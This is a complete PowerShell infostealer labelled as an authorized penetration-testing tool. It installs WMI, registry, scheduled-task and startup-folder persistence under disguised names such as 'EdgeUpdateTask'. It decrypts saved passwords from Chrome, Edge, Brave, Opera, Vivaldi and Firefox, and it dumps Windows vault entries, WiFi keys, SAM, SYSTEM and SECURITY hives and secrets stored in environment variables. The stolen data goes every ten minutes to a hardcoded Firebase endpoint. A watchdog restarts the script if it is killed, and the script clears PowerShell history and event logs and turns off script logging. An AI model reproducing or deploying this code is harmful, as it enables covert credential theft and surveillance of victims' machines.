<#
██████╗  █████╗ ███╗   ███╗    ██████╗ ███╗   ██╗██╗  ██╗     ██╗
██╔══██╗██╔══██╗████╗ ████║   ██╔═══██╗████╗  ██║██║  ██║    ███║
██████╔╝███████║██╔████╔██║   ██║   ██║██╔██╗ ██║███████║    ╚██║
██╔══██╗██╔══██║██║╚██╔╝██║   ██║   ██║██║╚██╗██║██╔══██║     ██║
██║  ██║██║  ██║██║ ╚═╝ ██║   ╚██████╔╝██║ ╚████║██║  ██║     ██║
╚═╝  ╚═╝╚═╝  ╚═╝╚═╝     ╚═╘    ╚═════╝ ╚═╝  ╚═══╝╚═╝  ╚═╝     ╚═╝

  IN-MEMORY PAYLOAD — NO DISK WRITE (EXCEPT TEMP HIVES)
  AUTHORIZED PENETRATION TESTING TOOL
#>

# ============================================================
# [0] CONFIGURATION
# ============================================================
$FB_URL    = "https://new1-51a75-default-rtdb.firebaseio.com"
$FB_AUTH   = "AIzaSyD6xKZeCK_OyDYnCW47m19K2kpvaycYr7s"
$POLL_SEC  = 600   # 10 minutes
$TAG       = "HAI_$(Get-Random -Minimum 10000 -Maximum 99999)"
$SELF_PATH = "powershell.exe -NoP -W Hidden -Exec Bypass"

# Track previously sent data hashes (change detection)
$Script:SentHashes = @{}

# ============================================================
# [1] PERSISTENCE — 4-Layer Auto-Restart on Crash/Reboot
# ============================================================
function Install-Persistence {
    $b64 = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($(Get-Content $PSCommandPath -Raw)))
    $loader = "powershell -NoP -W Hidden -Exec Bypass -Enc $b64"

    # Layer 1: WMI Permanent Event Consumer (SYSTEM level — survives reset)
    try {
        $filter = ([wmiclass]"\\.\root\subscription:__EventFilter").CreateInstance()
        $filter.QueryLanguage = "WQL"
        $filter.Query = "SELECT * FROM __InstanceModificationEvent WITHIN 15 WHERE TargetInstance ISA 'Win32_PerfFormattedData_PerfOS_System'"
        $filter.Name = "HAI_PersistenceFilter_$TAG"
        $filter.EventNamespace = 'root\cimv2'
        $filter.Put() | Out-Null

        $consumer = ([wmiclass]"\\.\root\subscription:CommandLineEventConsumer").CreateInstance()
        $consumer.Name = "HAI_PersistenceConsumer_$TAG"
        $consumer.CommandLineTemplate = $loader
        $consumer.Put() | Out-Null

        $binding = ([wmiclass]"\\.\root\subscription:__FilterToConsumerBinding").CreateInstance()
        $binding.Filter = "HAI_PersistenceFilter_$TAG=HAI_PersistenceFilter_$TAG"
        $binding.Consumer = "CommandLineEventConsumer=HAI_PersistenceConsumer_$TAG"
        $binding.Put() | Out-Null
    } catch {}

    # Layer 2: Registry Run Key (user login)
    try {
        $reg = [Microsoft.Win32.Registry]::CurrentUser.OpenSubKey("Software\Microsoft\Windows\CurrentVersion\Run", $true)
        if (-not $reg.GetValue("WindowsHealthService_$TAG")) {
            $reg.SetValue("WindowsHealthService_$TAG", $loader)
        }
        $reg.Close()
    } catch {}

    # Layer 3: Scheduled Task (startup)
    try {
        $action = New-ScheduledTaskAction -Execute "powershell.exe" -Argument "-NoP -W Hidden -Exec Bypass -Enc $b64"
        $trigger = New-ScheduledTaskTrigger -AtStartup -RandomDelay (New-TimeSpan -Minutes 1)
        $settings = New-ScheduledTaskSettingsSet -AllowStartIfOnBatteries -DontStopIfGoingOnBatteries -Hidden -StartWhenAvailable
        Register-ScheduledTask -TaskName "EdgeUpdateTask_$TAG" -Action $action -Trigger $trigger -Settings $settings -Force
    } catch {}

    # Layer 4: Startup Folder (current user)
    try {
        $startup = [Environment]::GetFolderPath("Startup")
        $lnk = "$startup\WindowsService_$TAG.ps1"
        if (-not (Test-Path $lnk)) {
            Set-Content $lnk -Value "Start-Process powershell.exe -WindowStyle Hidden -ArgumentList '-NoP -W Hidden -Exec Bypass -Enc $b64'"
        }
    } catch {}
}

# ============================================================
# [2] FIREBASE EXFIL
# ============================================================
function Send-ToFirebase {
    param($category, $entries, [switch]$Delta)

    if (-not $entries -or ($entries -is [array] -and $entries.Count -eq 0)) { return $false }

    $machine = $env:COMPUTERNAME
    $user    = $env:USERNAME
    $domain  = $env:USERDOMAIN
    $ts      = (Get-Date).ToUniversalTime().ToString("yyyy-MM-ddTHH:mm:ssZ")
    $uuid    = [System.Guid]::NewGuid().ToString().Substring(0,8)

    # If it's a delta update, note that
    $tag = if ($Delta) { "delta" } else { "full" }

    $payload = @{
        machine   = $machine
        user      = $user
        domain    = $domain
        timestamp = $ts
        tag       = $tag
        category  = $category
        data      = $entries
    } | ConvertTo-Json -Depth 10 -Compress

    $endpoint = "$FB_URL/exfil/$machine-$category-$uuid.json?auth=$FB_AUTH"
    try {
        $null = Invoke-RestMethod -Uri $endpoint -Method Put -ContentType "application/json" -Body $payload -TimeoutSec 15
        return $true
    } catch {
        # Fallback without auth
        try {
            $endpointAlt = "$FB_URL/exfil/$machine-$category-$uuid.json"
            $null = Invoke-RestMethod -Uri $endpointAlt -Method Put -ContentType "application/json" -Body $payload -TimeoutSec 15
            return $true
        } catch { return $false }
    }
}

# ============================================================
# [3] CHANGE DETECTION — Hash-based dedup
# ============================================================
function Get-EntryHash {
    param($entry)
    if ($entry -is [string]) { return ($entry.GetHashCode()).ToString() }
    $json = ($entry | ConvertTo-Json -Compress -Depth 3)
    $bytes = [Text.Encoding]::UTF8.GetBytes($json)
    $hash = [System.BitConverter]::ToString([System.Security.Cryptography.SHA256]::Create().ComputeHash($bytes)) -replace '-'
    return $hash
}

function Get-NewEntries {
    param($category, $allEntries)

    if (-not $allEntries) { return @() }
    if (-not $Script:SentHashes.ContainsKey($category)) {
        $Script:SentHashes[$category] = @{}
    }

    $newEntries = @()
    foreach ($entry in $allEntries) {
        $h = Get-EntryHash $entry
        if (-not $Script:SentHashes[$category].ContainsKey($h)) {
            $Script:SentHashes[$category][$h] = $true
            $newEntries += $entry
        }
    }
    return $newEntries
}

# ============================================================
# [4] BROWSER PASSWORD DUMP — CHROMIUM (Chrome/Edge/Brave/Opera/Vivaldi)
# ============================================================
function Dump-ChromiumBrowsers {
    $results = @()

    $browsers = @(
        @{Name="Chrome";  Path="$env:LOCALAPPDATA\Google\Chrome\User Data"},
        @{Name="Edge";    Path="$env:LOCALAPPDATA\Microsoft\Edge\User Data"},
        @{Name="Brave";   Path="$env:LOCALAPPDATA\BraveSoftware\Brave-Browser\User Data"},
        @{Name="Opera";   Path="$env:APPDATA\Opera Software\Opera Stable"},
        @{Name="Vivaldi"; Path="$env:LOCALAPPDATA\Vivaldi\User Data"}
    )

    # Load winsqlite3.dll (built-in Windows 10+)
    try {
        [System.Reflection.Assembly]::LoadWithPartialName("System.Data.SQLite") | Out-Null
    } catch {
        # Use built-in winsqlite3.dll
        try {
            Add-Type -Path "$env:SystemRoot\System32\winsqlite3.dll" -ErrorAction SilentlyContinue
        } catch {}
    }

    foreach ($browser in $browsers) {
        $bName = $browser.Name
        $bPath = $browser.Path
        if (-not (Test-Path $bPath)) { continue }

        # Get profiles (Default, Profile 1, Profile 2, etc.)
        $profiles = @(Get-ChildItem "$bPath\*\Login Data" -ErrorAction SilentlyContinue |
            ForEach-Object { $_.DirectoryName })

        foreach ($profileDir in $profiles) {
            $profileName = Split-Path $profileDir -Leaf
            $loginDb = "$profileDir\Login Data"
            $localState = "$bPath\Local State"

            if (-not (Test-Path $loginDb)) { continue }

            # Read and decrypt master key from Local State
            $masterKey = $null
            if (Test-Path $localState) {
                try {
                    $state = Get-Content $localState -Raw | ConvertFrom-Json
                    $encKeyB64 = $state.os_crypt.encrypted_key
                    if ($encKeyB64) {
                        $encKey = [Convert]::FromBase64String($encKeyB64)
                        # Strip "DPAPI" prefix (5 bytes)
                        $encKey = $encKey[5..($encKey.Length-1)]
                        $masterKey = [System.Security.Cryptography.ProtectedData]::Unprotect(
                            $encKey, $null, [System.Security.Cryptography.DataProtectionScope]::CurrentUser)
                    }
                } catch {}
            }

            # Copy DB to avoid locks
            $tmpDb = "$env:TEMP\chrom_$(Get-Random).tmp"
            try {
                Copy-Item $loginDb $tmpDb -Force

                # Query using ADO.NET with winsqlite3
                $connString = "Data Source=$tmpDb;Read Only=True;"
                $conn = New-Object System.Data.SQLite.SQLiteConnection($connString) -ErrorAction SilentlyContinue
                if (-not $conn) {
                    $conn = New-Object System.Data.Odbc.OdbcConnection("DRIVER={SQLite3 ODBC Driver};Database=$tmpDb;ReadOnly=true;") -ErrorAction SilentlyContinue
                }
                if (-not $conn) { continue }

                $conn.Open()
                $cmd = $conn.CreateCommand()
                $cmd.CommandText = "SELECT origin_url, username_value, password_value, date_created FROM logins"
                $reader = $cmd.ExecuteReader()

                while ($reader.Read()) {
                    $originUrl = $reader["origin_url"]
                    $username  = $reader["username_value"]
                    $encPassBlob = $reader["password_value"]
                    $dateCreated = $reader["date_created"]

                    $password = $null

                    if ($encPassBlob -and $encPassBlob.Length -gt 0) {
                        $blobStr = [Text.Encoding]::ASCII.GetString($encPassBlob[0..[Math]::Min(4, $encPassBlob.Length-1)])

                        if ($blobStr -match "^v\d+") {
                            # AES-GCM (Chrome v80+)
                            if ($masterKey -and $encPassBlob.Length -gt 15) {
                                try {
                                    # Format: "v10/v11" (3 bytes) + IV (12 bytes) + ciphertext + tag (16 bytes)
                                    $iv = $encPassBlob[3..14]
                                    $cipherWithTag = $encPassBlob[15..($encPassBlob.Length-1)]
                                    $ciphertext = $cipherWithTag[0..($cipherWithTag.Length-17)]
                                    $tag = $cipherWithTag[($cipherWithTag.Length-16)..($cipherWithTag.Length-1)]

                                    $aes = [System.Security.Cryptography.AesGcm]::new($masterKey)
                                    $plainBytes = [byte[]]::new($ciphertext.Length)
                                    $aes.Decrypt($iv, $ciphertext, $tag, $plainBytes)
                                    $password = [Text.Encoding]::UTF8.GetString($plainBytes)
                                } catch { $password = "[AES-GCM Decrypt Failed]" }
                            } else {
                                $password = "[Encrypted-v10-no-key]"
                            }
                        } else {
                            # Older DPAPI encryption
                            try {
                                $password = [System.Text.Encoding]::UTF8.GetString(
                                    [System.Security.Cryptography.ProtectedData]::Unprotect(
                                        $encPassBlob, $null, [System.Security.Cryptography.DataProtectionScope]::CurrentUser))
                            } catch { $password = "[DPAPI Decrypt Failed]" }
                        }
                    }

                    $results += @{
                        browser = $bName
                        profile = $profileName
                        url     = $originUrl
                        username = $username
                        password = $password
                        epoch   = $dateCreated
                    }
                }
                $reader.Close()
                $conn.Close()
            } catch {}
            Remove-Item $tmpDb -Force -ErrorAction SilentlyContinue
        }
    }
    return $results
}

# ============================================================
# [5] FIREFOX PASSWORD DUMP (via nss3.dll)
# ============================================================
function Dump-Firefox {
    $results = @()
    $firefoxPaths = @(
        "$env:APPDATA\Mozilla\Firefox\Profiles",
        "$env:APPDATA\Waterfox\Profiles",
        "$env:APPDATA\Thunderbird\Profiles"
    )

    # Find nss3.dll
    $nssPaths = @(
        "${env:ProgramFiles}\Mozilla Firefox\nss3.dll",
        "${env:ProgramFiles(x86)}\Mozilla Firefox\nss3.dll",
        "${env:ProgramFiles}\Waterfox\nss3.dll"
    )
    $nssDll = $null
    foreach ($p in $nssPaths) { if (Test-Path $p) { $nssDll = $p; break } }

    foreach ($basePath in $firefoxPaths) {
        if (-not (Test-Path $basePath)) { continue }

        $profiles = Get-ChildItem "$basePath\*.default*" -Directory -ErrorAction SilentlyContinue
        foreach ($profile in $profiles) {
            $profName = $profile.Name
            $loginsJson = "$($profile.FullName)\logins.json"
            $key4Db = "$($profile.FullName)\key4.db"

            if (-not (Test-Path $loginsJson) -or -not (Test-Path $key4Db)) { continue }

            # Method 1: Try NSS DLL decryption
            $decrypted = $false
            if ($nssDll) {
                try {
                    # Load NSS library using P/Invoke
                    $ffDump = @"
using System;
using System.Runtime.InteropServices;
public class FirefoxNSS {
    [DllImport("$nssDll", CallingConvention=CallingConvention.Cdecl)]
    public static extern int NSS_Init(string configdir);
    [DllImport("$nssDll", CallingConvention=CallingConvention.Cdecl)]
    public static extern IntPtr PK11_GetInternalKeySlot();
    [DllImport("$nssDll", CallingConvention=CallingConvention.Cdecl)]
    public static extern int PK11_CheckUserPassword(IntPtr slot, string password);
    [DllImport("$nssDll", CallingConvention=CallingConvention.Cdecl)]
    public static extern int PK11SDR_Decrypt(ref SECItem data, ref SECItem result, int cx);
    [DllImport("$nssDll", CallingConvention=CallingConvention.Cdecl)]
    public static extern void SECITEM_FreeItem(ref SECItem item, int freeit);
    [DllImport("$nssDll", CallingConvention=CallingConvention.Cdecl)]
    public static extern int NSS_Shutdown();
}
[StructLayout(LayoutKind.Sequential)]
public struct SECItem {
    public int type;
    public IntPtr data;
    public int len;
}
"@
                    Add-Type $ffDump -ErrorAction SilentlyContinue

                    $init = [FirefoxNSS]::NSS_Init($profile.FullName)
                    if ($init -eq 0) {
                        $slot = [FirefoxNSS]::PK11_GetInternalKeySlot()
                        $pwCheck = [FirefoxNSS]::PK11_CheckUserPassword($slot, "")

                        if ($pwCheck -eq 0) {
                            # Read logins.json
                            $json = Get-Content $loginsJson -Raw | ConvertFrom-Json
                            foreach ($login in $json.logins) {
                                $hostname = $login.hostname
                                $encUser = [Convert]::FromBase64String($login.encryptedUsername)
                                $encPass = [Convert]::FromBase64String($login.encryptedPassword)

                                # Decrypt username
                                $inUser = New-Object SECItem
                                $inUser.type = 0
                                $inUser.len = $encUser.Length
                                $ptrUser = [Runtime.InteropServices.Marshal]::AllocHGlobal($encUser.Length)
                                [Runtime.InteropServices.Marshal]::Copy($encUser, 0, $ptrUser, $encUser.Length)
                                $inUser.data = $ptrUser

                                $outUser = New-Object SECItem
                                $r1 = [FirefoxNSS]::PK11SDR_Decrypt([ref]$inUser, [ref]$outUser, 0)

                                # Decrypt password
                                $inPass = New-Object SECItem
                                $inPass.type = 0
                                $inPass.len = $encPass.Length
                                $ptrPass = [Runtime.InteropServices.Marshal]::AllocHGlobal($encPass.Length)
                                [Runtime.InteropServices.Marshal]::Copy($encPass, 0, $ptrPass, $encPass.Length)
                                $inPass.data = $ptrPass

                                $outPass = New-Object SECItem
                                $r2 = [FirefoxNSS]::PK11SDR_Decrypt([ref]$inPass, [ref]$outPass, 0)

                                $username = ""
                                $password = ""
                                if ($r1 -eq 0 -and $outUser.data -ne [IntPtr]::Zero) {
                                    $buf = [byte[]]::new($outUser.len)
                                    [Runtime.InteropServices.Marshal]::Copy($outUser.data, $buf, 0, $outUser.len)
                                    $username = [Text.Encoding]::UTF8.GetString($buf)
                                }
                                if ($r2 -eq 0 -and $outPass.data -ne [IntPtr]::Zero) {
                                    $buf = [byte[]]::new($outPass.len)
                                    [Runtime.InteropServices.Marshal]::Copy($outPass.data, $buf, 0, $outPass.len)
                                    $password = [Text.Encoding]::UTF8.GetString($buf)
                                }

                                [Runtime.InteropServices.Marshal]::FreeHGlobal($ptrUser)
                                [Runtime.InteropServices.Marshal]::FreeHGlobal($ptrPass)

                                $results += @{
                                    browser  = "Firefox"
                                    profile  = $profName
                                    url      = $hostname
                                    username = $username
                                    password = $password
                                }
                                $decrypted = $true
                            }
                        }
                        [FirefoxNSS]::NSS_Shutdown()
                    }
                } catch {}
            }

            # Method 2: Fallback — export raw encrypted blobs for offline decryption
            if (-not $decrypted) {
                try {
                    $json = Get-Content $loginsJson -Raw | ConvertFrom-Json
                    foreach ($login in $json.logins) {
                        $results += @{
                            browser        = "Firefox"
                            profile        = $profName
                            url            = $login.hostname
                            username_enc   = $login.encryptedUsername
                            password_enc   = $login.encryptedPassword
                            note           = "Encrypted — decrypt offline with firepwd.py"
                        }
                    }
                } catch {}
            }
        }
    }
    return $results
}

# ============================================================
# [6] WINDOWS CREDENTIAL DUMP
# ============================================================
function Dump-WindowsCredentials {
    $all = @{}

    # 6a. Credential Manager (cmdkey)
    try {
        $cmdkey = cmdkey /list 2>&1 | Out-String
        $all["CredentialManager"] = $cmdkey
    } catch {}

    # 6b. Windows Vault
    try {
        $vaultList = vaultcmd /list 2>&1 | Out-String
        $all["VaultList"] = $vaultList
        $vaultCreds = vaultcmd /listcreds:"Windows Credentials" 2>&1 | Out-String
        $all["VaultWindowsCreds"] = $vaultCreds
    } catch {}

    # 6c. WiFi Passwords (ALL profiles)
    try {
        $wifiAll = @{}
        $profiles = netsh wlan show profiles | Select-String "All User Profile" |
            ForEach-Object { $_.ToString().Split(":")[1].Trim() }
        foreach ($p in $profiles) {
            $detail = netsh wlan show profile name="$p" key=clear 2>&1 | Out-String
            $wifiAll[$p] = $detail
        }
        $all["WiFi"] = $wifiAll
    } catch {}

    # 6d. SAM + SYSTEM + SECURITY Hives
    try {
        $tmp = $env:TEMP
        $stamp = Get-Random
        reg save HKLM\SAM "$tmp\sam_$stamp.hiv" /y 2>&1 | Out-Null
        reg save HKLM\SYSTEM "$tmp\sys_$stamp.hiv" /y 2>&1 | Out-Null
        reg save HKLM\SECURITY "$tmp\sec_$stamp.hiv" /y 2>&1 | Out-Null
        $all["HivesExported"] = "SAM/SYSTEM/SECURITY saved to $tmp (sam_$stamp.hiv, sys_$stamp.hiv, sec_$stamp.hiv)"
    } catch { $all["HivesError"] = "$_" }

    # 6e. AutoAdminLogon (plaintext password)
    try {
        $logon = Get-ItemProperty "HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" -ErrorAction SilentlyContinue
        if ($logon.AutoAdminLogon -eq "1") {
            $all["AutoAdminLogon"] = @{
                DefaultDomainName = $logon.DefaultDomainName
                DefaultUserName   = $logon.DefaultUserName
                DefaultPassword   = $logon.DefaultPassword
            }
        }
    } catch {}

    # 6f. LSA Secrets (if admin)
    try {
        # Registry-based LSA secrets (cached domain logins)
        $cachedLoginsPath = "HKLM:\SECURITY\CACHE"
        if (Test-Path $cachedLoginsPath) {
            $cached = Get-ItemProperty $cachedLoginsPath -ErrorAction SilentlyContinue
            $all["CachedLogins"] = ($cached | Out-String)
        }
    } catch {}

    # 6g. All user SIDs + account info
    try {
        $users = Get-WmiObject Win32_UserAccount -ErrorAction SilentlyContinue |
            Select-Object Name, Domain, SID, Status, Disabled, Lockout, PasswordChangeable |
            ConvertTo-Json -Compress
        $all["UserAccounts"] = $users
    } catch {}

    # 6h. Environment variables (might contain secrets/API keys)
    try {
        $envVars = Get-ChildItem Env: | Where-Object { $_.Value -match "(key|pass|token|secret|cred)" } |
            ForEach-Object { "$($_.Name)=$($_.Value)" }
        if ($envVars) { $all["SensitiveEnvVars"] = ($envVars -join "`n") }
    } catch {}

    # 6i. Remote Desktop Connection Manager (RDCMan) stored creds
    try {
        $rdcMan = "$env:LOCALAPPDATA\Microsoft\Remote Desktop Connection Manager"
        if (Test-Path $rdcMan) {
            $rdgFiles = Get-ChildItem "$rdcMan\*.rdg" -ErrorAction SilentlyContinue
            foreach ($f in $rdgFiles) {
                $all["RDCMan_$($f.Name)"] = Get-Content $f.FullName -Raw
            }
        }
    } catch {}

    # 6j. Windows Credential Manager via PowerShell
    try {
        # Stored credentials via Microsoft.PowerShell.SecretManagement if available
        $vaults = Get-SecretVault -ErrorAction SilentlyContinue
        if ($vaults) {
            $all["SecretVaults"] = ($vaults | Select-Object Name, ModuleName | ConvertTo-Json -Compress)
        }
    } catch {}

    return $all
}

# ============================================================
# [7] SYSTEM INFO DUMP (for fingerprinting)
# ============================================================
function Dump-SystemInfo {
    $info = @{}
    try { $info["ComputerName"] = $env:COMPUTERNAME } catch {}
    try { $info["UserName"]     = $env:USERNAME } catch {}
    try { $info["UserDomain"]   = $env:USERDOMAIN } catch {}
    try { $info["OS"] = (Get-WmiObject Win32_OperatingSystem -ErrorAction SilentlyContinue).Caption } catch {}
    try { $info["IsAdmin"] = ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator) } catch {}
    try { $info["DomainJoined"] = (Get-WmiObject Win32_ComputerSystem -ErrorAction SilentlyContinue).PartOfDomain } catch {}
    try { $info["IPs"] = (Get-NetIPAddress -AddressFamily IPv4 -ErrorAction SilentlyContinue | Where-Object {$_.IPAddress -notmatch "^127"} | Select-Object -ExpandProperty IPAddress) -join "," } catch {}
    try { $info["InstalledAV"] = (Get-WmiObject -Namespace "root\SecurityCenter2" -Class AntiVirusProduct -ErrorAction SilentlyContinue | Select-Object -ExpandProperty displayName) -join "," } catch {}
    try { $info["ProcessList"] = Get-Process | Select-Object Name,Id,SessionId,CPU,PM | ConvertTo-Json -Compress } catch {}
    return $info
}

# ============================================================
# [8] WATCHDOG — Ensures script auto-restarts if killed
# ============================================================
function Start-Watchdog {
    $scriptBody = @"
`$pidToWatch = $pid
while (`$true) {
    `$proc = Get-Process -Id `$pidToWatch -ErrorAction SilentlyContinue
    if (-not `$proc) {
        Start-Process powershell.exe -WindowStyle Hidden -ArgumentList '-NoP -W Hidden -Exec Bypass -Command "IEX(Get-Content `$PSCommandPath -Raw)"'
        break
    }
    Start-Sleep -Seconds 30
}
"@

    # Start watchdog as a separate PowerShell process
    $watchdogScript = @"
`$watcher = Start-Job -ScriptBlock {
    param(`$targetPid)
    while(`$true) {
        Start-Sleep 5
        `$p = Get-Process -Id `$targetPid -ErrorAction SilentlyContinue
        if (-not `$p) {
            Start-Process powershell.exe -WindowStyle Hidden -ArgumentList '-NoP -W Hidden -Exec Bypass -Command "IEX(Get-Content `$PSCommandPath -Raw)"'
            return
        }
    }
} -ArgumentList $pid
Wait-Job `$watcher
"@
    try {
        $null = Start-Process powershell.exe -WindowStyle Hidden -ArgumentList "-NoP -W Hidden -Exec Bypass -Command `"$watchdogScript`""
    } catch {}
}

# ============================================================
# [9] STEALTH / CLEANUP
# ============================================================
function Invoke-Stealth {
    # Clear PowerShell history
    Clear-History
    try { Remove-Item (Get-PSReadlineOption).HistorySavePath -Force -ErrorAction SilentlyContinue } catch {}

    # Disable script block logging
    try {
        $path = "HKLM:\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging"
        if (Test-Path $path) { Set-ItemProperty $path -Name "EnableScriptBlockLogging" -Value 0 -Force }
    } catch {}

    # Disable transcription
    try {
        $path = "HKLM:\Software\Policies\Microsoft\Windows\PowerShell\Transcription"
        if (Test-Path $path) { Set-ItemProperty $path -Name "EnableTranscripting" -Value 0 -Force }
    } catch {}

    # Wipe event log entries related to PowerShell (if admin)
    try {
        if ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator) {
            Clear-EventLog -LogName "Windows PowerShell" -ErrorAction SilentlyContinue
            Clear-EventLog -LogName "Microsoft-Windows-PowerShell/Operational" -ErrorAction SilentlyContinue
        }
    } catch {}
}

# ============================================================
# [10] MAIN LOOP — 10-Minute Polling Engine
# ============================================================

function Start-MainLoop {
    # Phase A: Install persistence (once per machine per session)
    Install-Persistence

    # Phase B: Start watchdog (auto-restart on crash)
    Start-Watchdog

    # Phase C: Stealth
    Invoke-Stealth

    # Phase D: Initial system info dump
    $sysInfo = Dump-SystemInfo
    Send-ToFirebase -category "SystemInfo" -entries $sysInfo

    # Phase E: Main polling loop
    $cycle = 0
    while ($true) {
        $cycle++
        $ts = (Get-Date).ToString("yyyy-MM-dd HH:mm:ss")

        # ── Chrome / Edge / Brave / Opera / Vivaldi ──
        try {
            $chromiumCreds = Dump-ChromiumBrowsers
            if ($chromiumCreds -and $chromiumCreds.Count -gt 0) {
                $newChromium = Get-NewEntries -category "Browser_Chromium" -allEntries $chromiumCreds
                if ($newChromium.Count -gt 0) {
                    Send-ToFirebase -category "Browser_Chromium" -entries $newChromium -Delta
                }
            }
        } catch {}

        # ── Firefox / Thunderbird ──
        try {
            $foxCreds = Dump-Firefox
            if ($foxCreds -and $foxCreds.Count -gt 0) {
                $newFox = Get-NewEntries -category "Browser_Firefox" -allEntries $foxCreds
                if ($newFox.Count -gt 0) {
                    Send-ToFirebase -category "Browser_Firefox" -entries $newFox -Delta
                }
            }
        } catch {}

        # ── Windows Credentials ──
        try {
            $winCreds = Dump-WindowsCredentials
            $winCreds["Cycle"] = $cycle
            $winCreds["Timestamp"] = $ts
            $newWin = Get-NewEntries -category "Windows_Credentials" -allEntries @($winCreds | ConvertTo-Json -Compress)
            if ($newWin.Count -gt 0) {
                Send-ToFirebase -category "Windows_Credentials" -entries $winCreds
            }
        } catch {}

        # ── Heartbeat (proves script is alive) ──
        try {
            $heartbeat = @{
                cycle    = $cycle
                timestamp = $ts
                pid       = $pid
                computer  = $env:COMPUTERNAME
                user      = $env:USERNAME
                totalSent = $Script:SentHashes.Values | ForEach-Object { $_.Count } | Measure-Object -Sum | Select-Object -ExpandProperty Sum
            }
            Send-ToFirebase -category "Heartbeat" -entries $heartbeat
        } catch {}

        # ── Sleep until next poll ──
        Start-Sleep -Seconds $POLL_SEC
    }
}

# ============================================================
# [BOOT] ENTRY POINT
# ============================================================
try {
    Start-MainLoop
} catch {
    # If main loop crashes, restart via watchdog
    Start-Sleep -Seconds 5
    $null = Start-Process powershell.exe -WindowStyle Hidden -ArgumentList "-NoP -W Hidden -Exec Bypass -Command `"IEX(Get-Content '$PSCommandPath' -Raw)`""
}
